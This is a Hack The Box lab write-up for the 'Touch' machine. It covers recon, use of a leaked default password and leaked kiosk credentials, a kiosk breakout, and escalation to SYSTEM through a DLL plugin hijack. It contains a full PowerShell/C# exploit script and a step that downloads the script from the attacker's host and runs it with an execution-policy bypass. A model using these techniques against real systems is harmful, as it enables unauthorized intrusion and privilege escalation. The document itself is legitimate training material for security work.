# HTB Touch — Step-by-Step Pwn Guide

> **Scope:** Authorized Hack The Box machine  
> **Target:** `10.129.87.49`  
> **Hostname:** `KIOSK-042`

This writeup shows the clean solve path for **Touch**, including initial recon, DeviceHub access, kiosk breakout, local shell access, and privilege escalation to `NT AUTHORITY\SYSTEM`.

---

## 1. Recon the Machine

Start by scanning all TCP ports:

```bash
TARGET=10.129.87.49

nmap -Pn -p- --min-rate 4000 "$TARGET"
```

The important ports are:

```text
135   RPC
3389  RDP
5985  WinRM
8443  HTTP - Nexion DeviceHub
```

Enumerate those services:

```bash
nmap -Pn -sC -sV -p135,3389,5985,8443 "$TARGET"
```

Port `8443` is **HTTP**, not HTTPS.

Check the DeviceHub status endpoint:

```bash
curl -s http://10.129.87.49:8443/api/status | jq
```

Example output:

```json
{
  "device": "Nexion DeviceHub DH-100",
  "serial": "NX-DH-2024-B7042",
  "firmware": "1.4.2",
  "status": "online"
}
```

The important value is:

```text
NX-DH-2024-B7042
```

The login page hints that the default password is the device serial number.

---

## 2. Log In to Nexion DeviceHub

Use the serial number as the password:

```bash
curl -i \
  -c cookies.txt \
  -d 'password=NX-DH-2024-B7042' \
  http://10.129.87.49:8443/login
```

A successful login gives a session cookie.

Download the dashboard:

```bash
curl -s \
  -b cookies.txt \
  http://10.129.87.49:8443/dashboard \
  | tee dashboard.html
```

Search it for credentials:

```bash
grep -Ei 'user|pass|credential|kiosk' dashboard.html
```

The dashboard leaks Windows credentials:

```text
Username: KioskUser
Password: K!0sk2026#
```

So we have:

```text
KIOSK-042\KioskUser
K!0sk2026#
```

---

## 3. Connect Through RDP

Normal TLS RDP was unreliable, but legacy RDP security worked:

```bash
xfreerdp \
  /v:10.129.87.49 \
  /u:'KIOSK-042\KioskUser' \
  /p:'K!0sk2026#' \
  /sec:rdp \
  /cert:ignore \
  /w:1280 \
  /h:800
```

After logging in, you land inside the airline kiosk application.

The desktop is locked down, so the next goal is to break out of the kiosk.

---

## 4. Break Out of the Kiosk

The intended breakout is to deliberately disable the scanner.

Using the authenticated DeviceHub cookie from Kali:

```bash
curl -s \
  -b cookies.txt \
  -H 'Content-Type: application/json' \
  -d '{"powered":false}' \
  http://10.129.87.49:8443/api/scanner/power
```

Expected response:

```json
{"success":true,"powered":false}
```

Return to the RDP kiosk and try to use the passport scanner.

Because the scanner is offline, the kiosk shows an error with a troubleshooting/support link.

Click the support link.

It opens Microsoft Edge outside the kiosk at approximately:

```text
https://support.nexionsystems.com/docreader/troubleshoot
```

This is the kiosk breakout.

---

## 5. Get the User Flag

In Edge, navigate to:

```text
file:///C:/Users/KioskUser/Desktop/user.txt
```

The user flag on this instance was:

```text
[REDACTED]
```

---

## 6. Open a Real Command Prompt

Inside Edge, press:

```text
Ctrl + O
```

This opens a normal Windows file dialog.

Use it to launch:

```text
C:\Windows\System32\cmd.exe
```

Now confirm your identity:

```cmd
whoami
```

Expected:

```text
kiosk-042\kioskuser
```

At this point we have a real local Windows shell.

---

# Privilege Escalation

## 7. Check Group Membership

Run:

```cmd
whoami /groups
```

The important group is:

```text
KIOSK-042\Printer Administrators
```

This is **not** the built-in Windows Administrators group.

It is a custom local group.

---

## 8. Inspect the Nexion Printer Installation

Check the printer directory:

```cmd
dir "C:\Program Files\Nexion Systems\Printer\publish"
```

Important files:

```text
NexionPrinter.exe
NexionPrinter.dll
plugins\
```

Check the ACL on the plugin directory:

```cmd
icacls "C:\Program Files\Nexion Systems\Printer\publish\plugins"
```

The important permission is:

```text
KIOSK-042\Printer Administrators:(OI)(CI)(M)
```

`M` means **Modify**.

Because `KioskUser` belongs to `Printer Administrators`, we can write DLLs into the plugin directory.

Confirm this with a harmless test:

```cmd
echo TEST>"C:\Program Files\Nexion Systems\Printer\publish\plugins\test.txt"
```

Read it:

```cmd
type "C:\Program Files\Nexion Systems\Printer\publish\plugins\test.txt"
```

Delete it:

```cmd
del "C:\Program Files\Nexion Systems\Printer\publish\plugins\test.txt"
```

If all three commands work, the directory is writable.

---

## 9. Understand the Plugin Loader

`NexionPrinter.dll` contains a plugin loader.

Its logic is approximately:

```text
pluginDir = AppContext.BaseDirectory + "\plugins"

find every *.dll
    Assembly.LoadFrom(dll)

for every exported class:
    if the class contains a method called "Initialize":
        create an instance
        call Initialize()
```

There is no signature check and no special interface requirement.

A valid plugin only needs something like:

```csharp
public class Anything
{
    public void Initialize()
    {
        // our code runs here
    }
}
```

The printer process also monitors:

```text
C:\ProgramData\Nexion\printer-restart.trigger
```

When that file appears, the process reloads plugins.

The important chain is therefore:

```text
KioskUser
    ↓
Printer Administrators
    ↓
Writable NexionPrinter plugin directory
    ↓
Drop malicious DLL
    ↓
Create printer-restart.trigger
    ↓
NexionPrinter loads the DLL
    ↓
Initialize() executes as NT AUTHORITY\SYSTEM
```

---

## 10. Start a Simple HTTP Server on Kali

Find your HTB VPN address:

```bash
ip addr show tun0
```

In this solve, the Kali/WSL VPN IP was:

```text
10.10.14.38
```

Create a working directory:

```bash
mkdir -p /tmp/touch
cd /tmp/touch
```

Create the PowerShell exploit:

```bash
cat > /tmp/touch/pwn.ps1 <<'EOF'
$ErrorActionPreference='Stop'

$pluginDir='C:\Program Files\Nexion Systems\Printer\publish\plugins'
$trigger='C:\ProgramData\Nexion\printer-restart.trigger'

$dll="$env:USERPROFILE\Downloads\TouchRoot.dll"
$dest=Join-Path $pluginDir 'TouchRoot.dll'

$proof='C:\ProgramData\Nexion\touch-root.txt'

Remove-Item $dll -Force -ErrorAction SilentlyContinue
Remove-Item $dest -Force -ErrorAction SilentlyContinue
Remove-Item $proof -Force -ErrorAction SilentlyContinue

$src=@'
using System;
using System.IO;
using System.Diagnostics;
using System.Security.Principal;

public class TouchRoot
{
    public void Initialize()
    {
        try
        {
            string identity = WindowsIdentity.GetCurrent().Name;

            string root =
                @"C:\Users\Administrator\Desktop\root.txt";

            string result =
                "PLUGIN_EXECUTED=YES\r\n" +
                "IDENTITY=" + identity + "\r\n" +
                "PID=" +
                Process.GetCurrentProcess().Id +
                "\r\n" +
                "PROCESS=" +
                Process.GetCurrentProcess().ProcessName +
                "\r\n";

            if (File.Exists(root))
            {
                result +=
                    "ROOT_PATH=" + root + "\r\n" +
                    "ROOT_FLAG=" +
                    File.ReadAllText(root).Trim() +
                    "\r\n";
            }
            else
            {
                result += "ROOT_FLAG=NOT_FOUND\r\n";
            }

            File.WriteAllText(
                @"C:\ProgramData\Nexion\touch-root.txt",
                result
            );
        }
        catch(Exception ex)
        {
            File.WriteAllText(
                @"C:\ProgramData\Nexion\touch-root.txt",
                "ERROR=" + ex.ToString()
            );
        }
    }
}
'@

Write-Host "[*] Compiling plugin..."

Add-Type `
    -TypeDefinition $src `
    -Language CSharp `
    -OutputAssembly $dll `
    -OutputType Library

Write-Host "[+] Compiled: $dll"

Write-Host "[*] Copying plugin..."

Copy-Item $dll $dest -Force

Write-Host "[+] Plugin copied:"
Write-Host "    $dest"

Write-Host "[*] Creating reload trigger..."

'reload' | Set-Content $trigger -Force

Write-Host "[+] Trigger created."

Write-Host "[*] Waiting for privileged plugin execution..."

for($i=0;$i -lt 15;$i++)
{
    if(Test-Path $proof)
    {
        break
    }

    Start-Sleep -Seconds 1
}

Write-Host ""

if(Test-Path $proof)
{
    Write-Host "[+] SUCCESS"
    Write-Host ""
    Get-Content $proof
}
else
{
    Write-Host "[-] Plugin did not create proof file."
}
EOF
```

Start the HTTP server:

```bash
cd /tmp/touch

python3 -m http.server 8001 \
  --bind 10.10.14.38
```

Keep this terminal running.

---

## 11. Run the Privilege Escalation

Inside the Windows CMD shell, download the script:

```cmd
curl http://10.10.14.38:8001/pwn.ps1 -o pwn.ps1
```

Execute it:

```cmd
powershell -ep bypass -f pwn.ps1
```

Expected output:

```text
[*] Compiling plugin...
[+] Compiled

[*] Copying plugin...
[+] Plugin copied

[*] Creating reload trigger...
[+] Trigger created

[*] Waiting for privileged plugin execution...

[+] SUCCESS

PLUGIN_EXECUTED=YES
IDENTITY=NT AUTHORITY\SYSTEM
PID=2076
PROCESS=NexionPrinter
ROOT_PATH=C:\Users\Administrator\Desktop\root.txt
ROOT_FLAG=[REDACTED]
```

This proves our DLL was executed by `NexionPrinter` as:

```text
NT AUTHORITY\SYSTEM
```

The root flag on this instance was:

```text
[REDACTED]
```

---

# Why the Privilege Escalation Works

The vulnerability is simple once you understand the design.

`NexionPrinter.exe` is a privileged application that trusts DLLs inside:

```text
C:\Program Files\Nexion Systems\Printer\publish\plugins
```

The problem is that the low-privileged `KioskUser` belongs to:

```text
Printer Administrators
```

and that group has permission to modify the plugin folder.

So we can place our own DLL there.

The printer process later sees:

```text
C:\ProgramData\Nexion\printer-restart.trigger
```

and reloads all plugins.

Our DLL contains:

```csharp
public void Initialize()
```

so `NexionPrinter` loads the DLL and executes the method.

Because the printer process runs with SYSTEM privileges, our code also runs as:

```text
NT AUTHORITY\SYSTEM
```

That allows us to read:

```text
C:\Users\Administrator\Desktop\root.txt
```

---

# Full Attack Chain

```text
Port 8443
   ↓
/api/status leaks device serial
   ↓
Serial is DeviceHub default password
   ↓
DeviceHub dashboard leaks KioskUser password
   ↓
RDP as KioskUser
   ↓
Turn scanner off
   ↓
Scanner error exposes support hyperlink
   ↓
Edge breakout
   ↓
Ctrl+O → cmd.exe
   ↓
KioskUser is Printer Administrators
   ↓
Printer Administrators can modify NexionPrinter\plugins
   ↓
NexionPrinter automatically loads arbitrary DLLs
   ↓
Create printer-restart.trigger
   ↓
DLL Initialize() executes as SYSTEM
   ↓
Read root.txt
```

---

# Flags

```text
user.txt
[REDACTED]
```

```text
root.txt
[REDACTED]
```

---

## Final Notes

During the solve, MySQL enumeration revealed application credentials and was useful for understanding the box, but **MySQL is not required for the final root path**.

The clean privilege-escalation path is the **NexionPrinter plugin hijack**.
